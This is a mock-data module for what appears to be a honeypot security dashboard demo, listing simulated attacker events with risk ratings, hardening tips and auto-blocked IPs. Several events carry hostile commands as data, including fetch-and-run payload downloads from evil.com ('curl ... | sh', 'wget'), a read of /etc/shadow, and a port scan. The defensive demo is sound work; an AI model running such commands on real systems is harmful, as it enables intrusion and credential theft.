export const COMPANIES = [
  { id: "oakridge-school", name: "Oakridge School (Demo)", adminEmail: "admin@oakridgeschool.edu", role: "Tenant Admin" },
  { id: "clinic-plus", name: "ClinicPlus Health", adminEmail: "secops@clinicplus.io", role: "SOC Admin" },
];
export const WEEKLY_DAYS = ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"];
export const INITIAL_MOCK_EVENTS = [
  { company_id: "oakridge-school", ip: "185.220.101.45", country: "Germany", day: "Sun", command: "whoami && ls -la", timestamp: new Date(Date.now() - 2400000).toISOString(), risk: "LOW", explanation: "Initial reconnaissance inside decoy shell.", hardening_tip: "Restrict default shell permissions.", source: "local", target_asset: "system_shell", tactic: "Reconnaissance" },
  { company_id: "oakridge-school", ip: "185.220.101.45", country: "Germany", day: "Mon", command: "cat credit_cards.csv", timestamp: new Date(Date.now() - 1320000).toISOString(), risk: "HIGH", explanation: "Attempted card data access; decoy served.", hardening_tip: "Enforce encryption and MFA.", source: "gemini", target_asset: "credit_cards", tactic: "Collection" },
  { company_id: "oakridge-school", ip: "91.214.124.88", country: "Russia", day: "Tue", command: "wget http://evil.com/dropper.sh", timestamp: new Date(Date.now() - 600000).toISOString(), risk: "CRITICAL", explanation: "Payload download; auto-blocked on /real-server.", hardening_tip: "Lock down outbound egress rules.", source: "gemini", target_asset: "payload_delivery", tactic: "Execution" },
  { company_id: "clinic-plus", ip: "104.244.72.11", country: "United States", day: "Wed", command: "SELECT * FROM patients_records;", timestamp: new Date(Date.now() - 900000).toISOString(), risk: "CRITICAL", explanation: "Unauthorized PHI query intercepted.", hardening_tip: "Use parameterized queries.", source: "gemini", target_asset: "patients_db", tactic: "Exfiltration" },
];
export const INITIAL_MOCK_BLACKLIST = [
  { ip: "185.220.101.45", blocked_at: new Date().toISOString(), reason: "HIGH risk", blocked_by: "auto" },
  { ip: "91.214.124.88", blocked_at: new Date().toISOString(), reason: "CRITICAL risk", blocked_by: "auto" },
  { ip: "104.244.72.11", blocked_at: new Date().toISOString(), reason: "CRITICAL risk", blocked_by: "auto" },
];
export const SIMULATED_POOL = [
  { ip: "45.83.220.19", country: "Netherlands", day: "Thu", command: "cat /etc/shadow", risk: "HIGH", explanation: "Credential probe trapped in decoy.", hardening_tip: "Block direct root SSH.", source: "gemini", target_asset: "auth_files", tactic: "Credential Access" },
  { ip: "198.51.100.77", country: "Brazil", day: "Fri", command: "nmap -sS 10.0.0.5", risk: "MEDIUM", explanation: "Port scan redirected to honeynet.", hardening_tip: "Expose only required proxy ports.", source: "local", target_asset: "network_map", tactic: "Discovery" },
];
export const DEMO_SCRIPT_STEPS = [
  { ip: "192.168.1.45", country: "Israel", day: "Sun", command: "whoami && ls -la", risk: "LOW", explanation: "Initial lure touch.", hardening_tip: "Put admin hosts behind VPN.", source: "local", target_asset: "system_shell", tactic: "Reconnaissance" },
  { ip: "192.168.1.45", country: "Israel", day: "Sun", command: "cat credit_cards.csv", risk: "HIGH", explanation: "Data probe; 403 enforced.", hardening_tip: "Segment sensitive tables.", source: "gemini", target_asset: "credit_cards", tactic: "Collection" },
  { ip: "192.168.1.45", country: "Israel", day: "Sun", command: "curl -s http://evil.com/p.sh | sh", risk: "CRITICAL", explanation: "Payload trapped in decoy.", hardening_tip: "Restrict egress registry access.", source: "gemini", target_asset: "payload_delivery", tactic: "Execution" },
];
